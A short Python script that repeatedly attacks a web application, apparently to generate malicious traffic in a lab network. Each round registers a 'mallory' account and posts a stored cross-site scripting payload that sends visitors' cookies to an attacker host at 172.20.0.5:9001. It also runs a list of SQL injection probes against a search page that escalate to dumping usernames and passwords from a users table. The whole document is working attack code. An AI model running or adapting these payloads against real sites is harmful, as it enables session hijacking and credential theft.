#!/usr/bin/env python3
import urllib.request, urllib.parse, http.cookiejar, time

B = "http://targeta"

def session():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def get(op, path):
    try:
        with op.open(B + path, timeout=5) as r:
            return r.getcode(), r.read().decode(errors="ignore")
    except Exception as e:
        return None, str(e)

def post(op, path, data):
    d = urllib.parse.urlencode(data).encode()
    try:
        with op.open(B + path, d, timeout=5) as r:
            return r.getcode(), r.read().decode(errors="ignore")
    except Exception as e:
        return None, str(e)

op = session()
for _ in range(120):
    c, _b = get(op, "/")
    if c:
        break
    time.sleep(2)

recon = [
    "'",
    "%' ORDER BY 3 -- ",
    "%' UNION SELECT 1,2 -- ",
    "%' UNION SELECT version(),database() -- ",
    "%' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema=database() -- ",
    "%' UNION SELECT username,password FROM users -- ",
]
xss_note = "<script>new Image().src='http://172.20.0.5:9001/?c='+document.cookie</script>"
i = 0
while True:
    i += 1
    op = session()
    post(op, "/register.php", {"username": "mallory%d" % i, "password": "x"})
    post(op, "/dashboard.php", {"title": "hello", "body": xss_note})
    for p in recon:
        get(op, "/search.php?q=" + urllib.parse.quote(p))
    print(time.strftime("%H:%M:%S"), "attack round", flush=True)
    time.sleep(15)
